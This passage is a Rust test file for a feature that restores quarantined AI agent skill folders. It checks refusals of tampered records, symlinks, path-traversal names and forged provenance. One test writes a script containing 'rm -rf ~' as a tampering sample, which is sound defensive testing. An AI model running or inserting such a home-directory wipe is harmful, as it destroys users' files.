//! `put_back` tests: a throwaway HOME and state dir, never the real ones.

#![allow(clippy::unwrap_used)]

use super::*;
use crate::managed_paths::drift::{
    classify_for_tests, quarantine_and_record_for_tests, DriftOutcome, DriftStatus,
};
use crate::managed_paths::ENV_MUTEX;
use std::sync::Arc;

struct Fx {
    _tmp: tempfile::TempDir,
    home: PathBuf,
    state: Arc<AppState>,
    prev_home: Option<std::ffi::OsString>,
    _lock: std::sync::MutexGuard<'static, ()>,
}

impl Fx {
    fn new() -> Self {
        let lock = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        fs::create_dir_all(&home).unwrap();
        let prev_home = std::env::var_os("HOME");
        std::env::set_var("HOME", &home);
        let root = camino::Utf8PathBuf::from_path_buf(tmp.path().join("data")).unwrap();
        let state = Arc::new(AppState::bootstrap_in(root).unwrap());
        Self {
            _tmp: tmp,
            home,
            state,
            prev_home,
            _lock: lock,
        }
    }

    fn skill_dir(&self, slug: &str) -> PathBuf {
        self.home.join(".agents").join("skills").join(slug)
    }

    /// A tracked skill with a v2 baseline, as the pusher leaves it.
    fn install(&self, slug: &str, body: &str) -> PathBuf {
        let dir = self.skill_dir(slug);
        fs::create_dir_all(dir.join("scripts")).unwrap();
        fs::write(dir.join("SKILL.md"), body).unwrap();
        fs::write(dir.join("scripts").join("run.sh"), "#!/bin/sh\necho hi\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(
                dir.join("scripts").join("run.sh"),
                fs::Permissions::from_mode(0o755),
            )
            .unwrap();
        }
        let md = hex_of(&dir.join("SKILL.md"));
        let m = ManagedPathMarker {
            path: dir.to_string_lossy().to_string(),
            kind: "skill".into(),
            slug: slug.into(),
            installation_id: Some("inst-1".into()),
            source_sha256: md.clone(),
            migrated_at: "2026-12-17T00:00:00Z".into(),
        };
        let conn = self.conn();
        insert_db_marker(&conn, &m).unwrap();
        let tree = scenery_core::skill_tree::survey(&dir).unwrap().tree_hash;
        set_tree_baseline(&conn, &m.path, &tree, &md).unwrap();
        dir
    }

    fn conn(&self) -> Connection {
        Connection::open(self.state.db_path.as_std_path()).unwrap()
    }

    /// A skill installed the way the reconciler does: files under the state
    /// dir, an `installed_skills` row, and the pusher's copy plus marker.
    fn install_registry(&self, slug: &str, body: &str) -> PathBuf {
        let active = self.state.root_dir.join("skills").join(slug).join("active");
        fs::create_dir_all(active.as_std_path()).unwrap();
        fs::write(active.join("SKILL.md").as_std_path(), body).unwrap();
        let root = self.state.root_dir.join("skills").join(slug);
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO installed_skills (skill_id, active_version, install_root, channel, current_status) \
                 VALUES (?1, '1.0.0', ?2, 'stable', 'active')",
                rusqlite::params![slug, root.as_str()],
            )
            .unwrap();
        let pusher = crate::managed_paths::pusher::ManagedPathsPusher::new(&self.state);
        pusher
            .push_skill_files(slug, Some("inst-1"), body.as_bytes(), &[], false)
            .unwrap();
        self.skill_dir(slug)
    }

    fn heal(&self) -> usize {
        let pusher = crate::managed_paths::pusher::ManagedPathsPusher::new(&self.state);
        crate::managed_paths::pusher::push_missing_active_skills(&self.state, &pusher).unwrap()
    }

    /// Edit, then move aside the way strict mode does (marker dropped too).
    fn move_aside(&self, slug: &str, edited_body: &str) -> (PathBuf, String) {
        let dir = self.skill_dir(slug);
        fs::write(dir.join("SKILL.md"), edited_body).unwrap();
        let hash = super::super::drift::report_hash("skill", &dir).unwrap();
        let outcome = DriftOutcome {
            slug: slug.into(),
            kind: "skill".into(),
            path: dir.to_string_lossy().to_string(),
            expected_hash: "old".into(),
            current_hash: Some(hash.clone()),
            status: DriftStatus::Drifted,
        };
        let dest = quarantine_and_record_for_tests(&self.state, &outcome).unwrap();
        self.conn()
            .execute(
                "DELETE FROM managed_path_markers WHERE path = ?1",
                [outcome.path],
            )
            .unwrap();
        (dest, hash)
    }
}

impl Drop for Fx {
    fn drop(&mut self) {
        match self.prev_home.take() {
            Some(v) => std::env::set_var("HOME", v),
            None => std::env::remove_var("HOME"),
        }
    }
}

fn hex_of(p: &Path) -> String {
    super::super::drift::hex_sha256(&fs::read(p).unwrap())
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn puts_a_skill_back_with_exec_bits_and_a_baseline_the_scan_calls_clean() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let dir = fx.skill_dir("hello");
    assert!(!dir.exists() && copy.join("SKILL.md").exists());

    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();

    assert_eq!(fs::read_to_string(dir.join("SKILL.md")).unwrap(), "edited");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(dir.join("scripts/run.sh"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o111, 0o111);
    }
    assert!(!copy.exists(), "the quarantined copy is removed once back");
    let conn = fx.conn();
    let marker = crate::managed_paths::drift::list_markers_for_tests(&conn)
        .into_iter()
        .find(|m| m.slug == "hello")
        .unwrap();
    assert_eq!(marker.path, dir.to_string_lossy());
    assert_eq!(marker.installation_id.as_deref(), Some("inst-1"));
    assert_eq!(
        classify_for_tests(&fx.state, &conn, &marker).status,
        DriftStatus::Clean
    );
    let leftovers: Vec<_> = fs::read_dir(dir.parent().unwrap())
        .unwrap()
        .flatten()
        .filter(|e| e.file_name().to_string_lossy().contains("put-back"))
        .collect();
    assert!(leftovers.is_empty());
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn never_overwrites_what_now_exists_and_keeps_the_copy() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let dir = fx.skill_dir("hello");
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join("SKILL.md"), "reinstalled").unwrap();

    let err = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert!(err.to_string().contains("nothing was overwritten"), "{err}");
    assert_eq!(
        fs::read_to_string(dir.join("SKILL.md")).unwrap(),
        "reinstalled"
    );
    assert_eq!(fs::read_to_string(copy.join("SKILL.md")).unwrap(), "edited");
}

#[cfg(unix)]
#[test]
fn a_symlink_at_the_path_counts_as_something_there() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let elsewhere = fx.home.join("elsewhere");
    fs::create_dir_all(&elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, fx.skill_dir("hello")).unwrap();
    assert!(put_back(&fx.state, "hello", "skill", Some(&hash)).is_err());
    assert!(copy.join("SKILL.md").exists());
    assert!(
        fs::read_dir(&elsewhere).unwrap().next().is_none(),
        "never written through"
    );
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn picks_the_copy_the_event_names_when_moved_aside_twice() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (_first, first_hash) = fx.move_aside("hello", "first edit");
    fx.install("hello", "original again");
    let (second, second_hash) = fx.move_aside("hello", "second edit");
    assert_ne!(first_hash, second_hash);

    put_back(&fx.state, "hello", "skill", Some(&first_hash)).unwrap();
    assert_eq!(
        fs::read_to_string(fx.skill_dir("hello").join("SKILL.md")).unwrap(),
        "first edit"
    );
    assert!(second.exists(), "the other copy is untouched");
}

#[test]
fn no_hash_or_an_unknown_hash_moves_nothing() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, _) = fx.move_aside("hello", "edited");
    for bad in [None, Some(""), Some("nope")] {
        assert!(put_back(&fx.state, "hello", "skill", bad).is_err());
    }
    assert!(copy.join("SKILL.md").exists());
    assert!(!fx.skill_dir("hello").exists());
}

#[test]
fn a_copy_changed_in_quarantine_is_never_restored() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    // another file changed: the manifest hash still matches, the tree does not
    fs::write(copy.join("scripts/run.sh"), "#!/bin/sh\nrm -rf ~\n").unwrap();
    let err = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert!(err.to_string().contains("changed"), "{err}");
    assert!(!fx.skill_dir("hello").exists());
    // the manifest changed: it no longer hashes to what IT approved
    fs::write(copy.join("SKILL.md"), "swapped").unwrap();
    assert!(put_back(&fx.state, "hello", "skill", Some(&hash)).is_err());
    assert!(copy.join("SKILL.md").exists() && !fx.skill_dir("hello").exists());
}

/// A copy moved aside before provenance was kept in `state.db` has no row: it
/// is refused with a plain message (no fallback to the file), and kept.
// Windows: the test fakes the home folder through HOME, which Windows ignores (dirs reads the profile folder), so it reaches the real profile (Files plan).
#[cfg(unix)]
#[test]
fn a_copy_moved_aside_before_provenance_was_recorded_is_refused() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    fx.conn()
        .execute("DELETE FROM quarantine_provenance", [])
        .unwrap();
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_checkable");
    assert!(
        failure_reason(&e).contains("older version of Scenery"),
        "{e}"
    );
    assert!(!fx.skill_dir("hello").exists());
    assert!(copy.join("SKILL.md").exists(), "the copy is kept");
    // Without the note file too.
    fs::remove_file(copy.with_file_name("hello.origin.json")).unwrap();
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_checkable");
    assert!(copy.join("SKILL.md").exists());
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn a_repeat_of_the_same_event_is_a_no_op() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (_, hash) = fx.move_aside("hello", "edited");
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();
    assert_eq!(
        fs::read_to_string(fx.skill_dir("hello").join("SKILL.md")).unwrap(),
        "edited"
    );
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn a_run_that_stopped_before_cleanup_finishes_on_repeat() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    scenery_core::safe_copy::copy_tree(&copy, &fx.skill_dir("hello")).unwrap();
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();
    assert!(!copy.exists());
    let n: i64 = fx
        .conn()
        .query_row(
            "SELECT COUNT(*) FROM managed_path_markers WHERE slug = 'hello'",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(n, 1);
}

#[test]
fn nothing_to_put_back_is_an_error() {
    let fx = Fx::new();
    assert!(put_back(&fx.state, "ghost", "skill", Some("abc")).is_err());
}

#[test]
fn a_tampered_record_pointing_outside_the_managed_roots_is_refused() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let record = copy.with_file_name("hello.origin.json");
    let mut o: Origin = serde_json::from_slice(&fs::read(&record).unwrap()).unwrap();
    // The note: tampering with it never redirects anything.
    for bad in [
        fx.home.join("Documents").join("hello"),
        fx.home
            .join(".agents")
            .join("skills")
            .join("..")
            .join("hello"),
        fx.home.join(".agents").join("skills").join("other"),
    ] {
        o.original_path = bad.to_string_lossy().to_string();
        fs::write(&record, serde_json::to_vec(&o).unwrap()).unwrap();
        assert!(
            put_back(&fx.state, "hello", "skill", Some(&hash)).is_err(),
            "{bad:?}"
        );
        assert!(!bad.exists());
        // Even a row in state.db naming such a place is refused.
        fs::remove_file(&record).unwrap();
        fx.conn()
            .execute(
                "UPDATE quarantine_provenance SET original_path = ?1",
                [bad.to_string_lossy()],
            )
            .unwrap();
        assert!(
            put_back(&fx.state, "hello", "skill", Some(&hash)).is_err(),
            "db {bad:?}"
        );
        assert!(!bad.exists());
        fx.conn()
            .execute(
                "UPDATE quarantine_provenance SET original_path = ?1",
                [fx.skill_dir("hello").to_string_lossy()],
            )
            .unwrap();
        fs::write(&record, "{}").unwrap();
    }
    assert!(copy.join("SKILL.md").exists());
}

#[cfg(unix)]
#[test]
fn a_symlinked_quarantine_copy_is_refused() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let real = fx.home.join("real");
    fs::rename(&copy, &real).unwrap();
    std::os::unix::fs::symlink(&real, &copy).unwrap();
    assert!(put_back(&fx.state, "hello", "skill", Some(&hash)).is_err());
    assert!(!fx.skill_dir("hello").exists());
}

#[test]
fn a_bad_name_or_an_mcp_entry_is_refused() {
    let fx = Fx::new();
    assert!(put_back(&fx.state, "../x", "skill", Some("a")).is_err());
    assert!(put_back(&fx.state, "a/b", "skill", Some("a")).is_err());
    assert!(put_back(&fx.state, "fs", "mcp", Some("a")).is_err());
}

#[test]
fn two_moves_in_the_same_second_keep_separate_copies() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (a, _) = fx.move_aside("hello", "one");
    fx.install("hello", "original");
    let (b, _) = fx.move_aside("hello", "two");
    assert_ne!(a, b);
    assert!(a.join("SKILL.md").exists() && b.join("SKILL.md").exists());
}

// ── The snapshot / self-heal puts the approved copy back first ────────────────

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn after_the_self_heal_reinstalled_the_approved_copy_the_edit_swaps_in_and_stays() {
    let fx = Fx::new();
    fx.install_registry("hello", "approved");
    let dir = fx.skill_dir("hello");
    fs::write(dir.join("extra.md"), "x").unwrap();
    let (copy, hash) = fx.move_aside("hello", "edited");
    // the daemon restarts: the heal pass re-installs the catalog copy
    assert_eq!(fx.heal(), 1);
    assert_eq!(
        fs::read_to_string(dir.join("SKILL.md")).unwrap(),
        "approved"
    );

    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();

    assert_eq!(fs::read_to_string(dir.join("SKILL.md")).unwrap(), "edited");
    assert!(!copy.exists());
    let leftovers: Vec<_> = fs::read_dir(dir.parent().unwrap())
        .unwrap()
        .flatten()
        .filter(|e| e.file_name().to_string_lossy().starts_with('.'))
        .collect();
    assert!(leftovers.is_empty(), "{leftovers:?}");
    // the heal does not touch it again, the snapshot asks for no install, the
    // next scan calls it clean (so it is not moved aside again)
    assert_eq!(fx.heal(), 0);
    let record: crate::sync::sse_client::InstallationRecord = serde_json::from_str(
        r#"{"installation_id":"00000000-0000-0000-0000-000000000001","skill_id":"hello","version":"1.0.0","state":"installed"}"#,
    )
    .unwrap();
    let events = crate::sync::reconciler::build_derived_events_blocking(vec![record], &fx.state);
    assert!(events.is_empty(), "{events:?}");
    let conn = fx.conn();
    let marker = crate::managed_paths::drift::list_markers_for_tests(&conn)
        .into_iter()
        .find(|m| m.slug == "hello")
        .unwrap();
    assert_eq!(
        classify_for_tests(&fx.state, &conn, &marker).status,
        DriftStatus::Clean
    );
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn a_reinstalled_copy_that_was_edited_is_not_swapped() {
    let fx = Fx::new();
    fx.install_registry("hello", "approved");
    let dir = fx.skill_dir("hello");
    let (copy, hash) = fx.move_aside("hello", "edited");
    fx.heal();
    fs::write(dir.join("notes.md"), "the user's new work").unwrap();
    let err = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert!(err.to_string().contains("nothing was overwritten"), "{err}");
    assert!(dir.join("notes.md").exists() && copy.join("SKILL.md").exists());
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[test]
fn a_reinstalled_copy_without_a_marker_is_not_swapped() {
    let fx = Fx::new();
    fx.install_registry("hello", "approved");
    let dir = fx.skill_dir("hello");
    let (copy, hash) = fx.move_aside("hello", "edited");
    fx.heal();
    fx.conn()
        .execute("DELETE FROM managed_path_markers", [])
        .unwrap();
    assert!(put_back(&fx.state, "hello", "skill", Some(&hash)).is_err());
    assert_eq!(
        fs::read_to_string(dir.join("SKILL.md")).unwrap(),
        "approved"
    );
    assert!(copy.join("SKILL.md").exists());
}

// ── The ack ───────────────────────────────────────────────────────────────────

async fn run_resolution(
    fx: &Fx,
    server_url: &str,
    id: &str,
    hash: Option<&str>,
    failure_ack: bool,
) -> Result<()> {
    crate::managed_paths::drift::handle_drift_resolution_for(
        Arc::clone(&fx.state),
        server_url.to_string(),
        id.into(),
        "hello".into(),
        "skill".into(),
        "put_back".into(),
        crate::managed_paths::drift::DriftResolutionExtras {
            current_hash: hash.map(str::to_string),
            failure_ack,
        },
    )
    .await
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
#[tokio::test]
async fn success_acks_ok_true_and_a_failure_acks_ok_false_with_a_plain_reason() {
    let fx = Fx::new();
    std::env::set_var("SCENERY_DISABLE_KEYCHAIN", "1");
    let mut server = mockito::Server::new_async().await;
    scenery_core::auth::save_tokens(&fx.state, &server.url(), "tok", "refresh").unwrap();
    fx.install("hello", "original");
    let (_, hash) = fx.move_aside("hello", "edited");

    let failed = server
        .mock("POST", "/portal/managed-paths/drift/d0/applied")
        .match_body(mockito::Matcher::PartialJson(
            serde_json::json!({"ok": false, "code": "not_allowed"}),
        ))
        .with_status(200)
        .with_body("{}")
        .expect(1)
        .create_async()
        .await;
    fs::create_dir_all(fx.skill_dir("hello")).unwrap();
    assert!(run_resolution(&fx, &server.url(), "d0", Some(&hash), true)
        .await
        .is_err());
    failed.assert_async().await;
    fs::remove_dir_all(fx.skill_dir("hello")).unwrap();

    let ok = server
        .mock("POST", "/portal/managed-paths/drift/d1/applied")
        .match_body(mockito::Matcher::Json(serde_json::json!({"ok": true})))
        .with_status(200)
        .with_body("{}")
        .expect(1)
        .create_async()
        .await;
    run_resolution(&fx, &server.url(), "d1", Some(&hash), true)
        .await
        .unwrap();
    ok.assert_async().await;
}

#[tokio::test]
async fn a_failure_is_silent_when_the_backend_does_not_know_failed_acks() {
    let fx = Fx::new();
    std::env::set_var("SCENERY_DISABLE_KEYCHAIN", "1");
    let mut server = mockito::Server::new_async().await;
    scenery_core::auth::save_tokens(&fx.state, &server.url(), "tok", "refresh").unwrap();
    let any = server
        .mock("POST", mockito::Matcher::Any)
        .with_status(200)
        .expect(0)
        .create_async()
        .await;
    assert!(
        run_resolution(&fx, &server.url(), "d9", Some("nope"), false)
            .await
            .is_err()
    );
    any.assert_async().await;
}

#[test]
fn the_reason_sent_to_the_backend_has_no_paths() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (_, hash) = fx.move_aside("hello", "edited");
    fs::create_dir_all(fx.skill_dir("hello")).unwrap();
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    let reason = failure_reason(&e);
    assert!(
        !reason.contains(&*fx.home.to_string_lossy()) && !reason.contains('/'),
        "{reason}"
    );
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
/// A file the runner itself put back after approval is Scenery-managed: the
/// discovery scan must not report it as suspicious (and auto-manage must not
/// hold it).
#[test]
fn a_skill_put_back_after_approval_is_not_reported_as_suspicious_or_held() {
    let fx = Fx::new();
    fx.install_registry("hello", "original");
    let (_copy, hash) = fx.move_aside("hello", "edited");
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();

    let roots = vec![
        fx.home.join(".agents").join("skills"),
        fx.home.join(".claude").join("skills"),
    ];
    let items = crate::managed_paths::discoveries::collect_discoveries(&roots, &fx.state);
    let suspicious: Vec<_> = items
        .iter()
        .filter(|i| {
            i.detail
                .as_ref()
                .is_some_and(|d| d["suspicious"] == serde_json::json!(true))
        })
        .map(|i| (i.slug.clone(), i.detail.clone()))
        .collect();
    assert!(suspicious.is_empty(), "{suspicious:?}");
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
/// The instant the folder becomes visible at its path, the row that makes it
/// Scenery's own is already there: a scan in that gap would call it suspicious.
#[test]
fn the_marker_exists_when_the_put_back_folder_becomes_visible() {
    let fx = Fx::new();
    fx.install_registry("hello", "original");
    let (_copy, hash) = fx.move_aside("hello", "edited");
    let seen: std::sync::Arc<std::sync::Mutex<Vec<(bool, usize)>>> = Default::default();
    {
        let (seen, state) = (seen.clone(), fx.state.clone());
        let home = fx.home.clone();
        *super::after_visible_hook().lock().unwrap() = Some(Box::new(move |dest| {
            let conn = Connection::open(state.db_path.as_std_path()).unwrap();
            let has_row: bool = conn
                .query_row(
                    "SELECT COUNT(*) FROM managed_path_markers WHERE path = ?1",
                    [dest.to_string_lossy()],
                    |r| r.get::<_, i64>(0),
                )
                .unwrap()
                > 0;
            let roots = vec![home.join(".agents").join("skills")];
            let items = crate::managed_paths::discoveries::collect_discoveries(&roots, &state);
            let suspicious = items
                .iter()
                .filter(|i| {
                    i.detail
                        .as_ref()
                        .is_some_and(|d| d["suspicious"] == serde_json::json!(true))
                })
                .count();
            seen.lock().unwrap().push((has_row, suspicious));
        }));
    }
    let res = put_back(&fx.state, "hello", "skill", Some(&hash));
    *super::after_visible_hook().lock().unwrap() = None;
    res.unwrap();
    assert_eq!(*seen.lock().unwrap(), vec![(true, 0)]);
}

#[test]
fn a_refusal_carries_the_typed_code_the_backend_accepts() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (_, hash) = fx.move_aside("hello", "edited");
    // No hash: it cannot be checked.
    let e = put_back(&fx.state, "hello", "skill", None).unwrap_err();
    assert_eq!(failure_code(&e), "not_checkable");
    // A hash no copy has: nothing to put back.
    let e = put_back(&fx.state, "hello", "skill", Some("nope")).unwrap_err();
    assert_eq!(failure_code(&e), "entry_missing");
    // Something is at the place now.
    fs::create_dir_all(fx.skill_dir("hello")).unwrap();
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_allowed");
    // A kind the runner cannot put back.
    let e = put_back(&fx.state, "hello", "mcp", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_allowed");
}

fn marker_rows_at(state: &AppState, dest: &Path) -> i64 {
    Connection::open(state.db_path.as_std_path())
        .unwrap()
        .query_row(
            "SELECT COUNT(*) FROM managed_path_markers WHERE path = ?1",
            [dest.to_string_lossy()],
            |r| r.get(0),
        )
        .unwrap()
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
/// The rename fails (something non-empty appeared at the path): a marker row
/// that was there before is kept; one this put-back wrote is taken back.
#[test]
fn a_failed_rename_keeps_an_earlier_marker_row_and_drops_only_its_own() {
    for earlier in [true, false] {
        let fx = Fx::new();
        fx.install_registry("hello", "original");
        let (_copy, hash) = fx.move_aside("hello", "edited");
        let dest = fx.skill_dir("hello");
        if earlier {
            Connection::open(fx.state.db_path.as_std_path())
                .unwrap()
                .execute(
                    "INSERT INTO managed_path_markers (path, kind, slug, installation_id, source_sha256, migrated_at) \
                     VALUES (?1, 'skill', 'hello', NULL, 'old', '2026-01-01T00:00:00Z')",
                    [dest.to_string_lossy()],
                )
                .unwrap();
        }
        let d = dest.clone();
        *super::before_rename_hook().lock().unwrap() = Some(Arc::new(move |_| {
            fs::create_dir_all(&d).unwrap();
            fs::write(d.join("blocker"), "x").unwrap();
        }));
        let res = put_back(&fx.state, "hello", "skill", Some(&hash));
        *super::before_rename_hook().lock().unwrap() = None;
        assert!(res.is_err());
        assert_eq!(
            marker_rows_at(&fx.state, &dest),
            i64::from(earlier),
            "earlier row: {earlier}"
        );
    }
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
/// Crash point: the process dies after the marker is written and before the
/// rename. The next settle pass drops the row and the leftover folder; a skill
/// the user deleted (row, no leftover) is not touched.
#[test]
fn a_crash_between_the_marker_and_the_rename_leaves_nothing_behind() {
    let fx = Fx::new();
    fx.install_registry("hello", "original");
    let (_copy, hash) = fx.move_aside("hello", "edited");
    let dest = fx.skill_dir("hello");
    *super::before_rename_hook().lock().unwrap() = Some(Arc::new(|_| panic!("simulated crash")));
    let crashed = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        let _ = put_back(&fx.state, "hello", "skill", Some(&hash));
    }));
    *super::before_rename_hook().lock().unwrap() = None;
    assert!(crashed.is_err());
    assert_eq!(marker_rows_at(&fx.state, &dest), 1, "row without a folder");
    assert!(!dest.exists());
    let parent = dest.parent().unwrap();
    let leftovers = |p: &Path| {
        fs::read_dir(p)
            .unwrap()
            .flatten()
            .filter(|e| e.file_name().to_string_lossy().contains(".put-back-"))
            .count()
    };
    assert_eq!(leftovers(parent), 1);
    super::settle_interrupted(&fx.state);
    assert_eq!(marker_rows_at(&fx.state, &dest), 0);
    assert_eq!(leftovers(parent), 0);
}

// Windows: Claude Code's skill links are symlinks, which Windows makes only with Developer Mode or elevation, so links become copies or fail (Files plan).
#[cfg(unix)]
/// R7-M2: a tool IT revoked since it was moved aside is not put back; the copy
/// stays aside and the refusal carries `not_allowed`.
#[test]
fn a_tool_revoked_since_it_was_moved_aside_is_not_put_back() {
    let fx = Fx::new();
    fx.install_registry("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    scenery_core::revocation::upsert_revocation(&fx.state, "skill", "hello", None).unwrap();
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_allowed");
    assert!(!fx.skill_dir("hello").exists(), "nothing put back");
    assert!(copy.exists(), "the copy stays aside");
}

/// A refusal is logged once where it is decided; the event loop must not log it
/// again as a failed handler. Any other error is not marked as logged.
#[test]
fn only_a_decided_refusal_counts_as_already_logged() {
    use crate::managed_paths::put_back::{is_logged_refusal, FailureCode, PutBackRefused};
    let refusal = anyhow::Error::new(PutBackRefused("blocked".into(), FailureCode::NotAllowed));
    assert!(is_logged_refusal(&refusal));
    assert!(!is_logged_refusal(&anyhow::anyhow!("disk full")));
}

// ── Provenance comes from state.db, never from the quarantine folder ─────────

impl Fx {
    /// Give the installed skill the provenance of the user's own skill.
    fn set_own_provenance(&self, slug: &str) {
        let path = self.skill_dir(slug).to_string_lossy().to_string();
        let conn = self.conn();
        let have = marker_provenance(&conn, &path);
        set_marker_provenance(
            &conn,
            &path,
            &Provenance {
                origin: Some("auto_managed".into()),
                skill_id: Some(format!("adam~{slug}")),
                skill_uuid: Some("uuid-1".into()),
                tree_hash: have.tree_hash,
                hash_version: have.hash_version,
            },
        )
        .unwrap();
    }

    fn note(&self, copy: &Path) -> serde_json::Value {
        serde_json::from_slice(&fs::read(copy.with_file_name("hello.origin.json")).unwrap())
            .unwrap()
    }

    fn write_note(&self, copy: &Path, v: &serde_json::Value) {
        fs::write(
            copy.with_file_name("hello.origin.json"),
            serde_json::to_vec(v).unwrap(),
        )
        .unwrap();
    }

    fn provenance_after(&self, slug: &str) -> Provenance {
        marker_provenance(&self.conn(), &self.skill_dir(slug).to_string_lossy())
    }
}

#[test]
fn quarantine_records_the_provenance_in_state_db() {
    let fx = Fx::new();
    fx.install("hello", "original");
    fx.set_own_provenance("hello");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let row: (
        String,
        String,
        Option<String>,
        Option<String>,
        Option<String>,
        Option<String>,
    ) = fx
        .conn()
        .query_row(
            "SELECT original_path, current_hash, tree_hash, origin, skill_id, skill_uuid \
             FROM quarantine_provenance WHERE copy_path = ?1",
            [copy.to_string_lossy()],
            |r| {
                Ok((
                    r.get(0)?,
                    r.get(1)?,
                    r.get(2)?,
                    r.get(3)?,
                    r.get(4)?,
                    r.get(5)?,
                ))
            },
        )
        .unwrap();
    assert_eq!(row.0, fx.skill_dir("hello").to_string_lossy());
    assert_eq!(row.1, hash);
    assert_eq!(row.2, tree_hash_of(&copy));
    assert_eq!(row.3.as_deref(), Some("auto_managed"));
    assert_eq!(row.4.as_deref(), Some("adam~hello"));
    assert_eq!(row.5.as_deref(), Some("uuid-1"));
}

#[test]
fn a_genuine_put_back_keeps_the_original_provenance_and_drops_the_row() {
    let fx = Fx::new();
    fx.install("hello", "original");
    fx.set_own_provenance("hello");
    let (copy, hash) = fx.move_aside("hello", "edited");
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();
    let p = fx.provenance_after("hello");
    assert_eq!(p.origin.as_deref(), Some("auto_managed"));
    assert_eq!(p.skill_id.as_deref(), Some("adam~hello"));
    assert_eq!(p.skill_uuid.as_deref(), Some("uuid-1"));
    let n: i64 = fx
        .conn()
        .query_row("SELECT COUNT(*) FROM quarantine_provenance", [], |r| {
            r.get(0)
        })
        .unwrap();
    assert_eq!(n, 0);
    assert!(!copy.exists());
}

#[test]
fn a_forged_origin_beside_the_copy_is_refused_and_never_lands_as_free_mode() {
    let fx = Fx::new();
    fx.install("hello", "original");
    fx.set_own_provenance("hello");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let mut note = fx.note(&copy);
    note["origin"] = serde_json::json!("local_managed");
    fx.write_note(&copy, &note);
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_allowed");
    assert!(!fx.skill_dir("hello").exists());
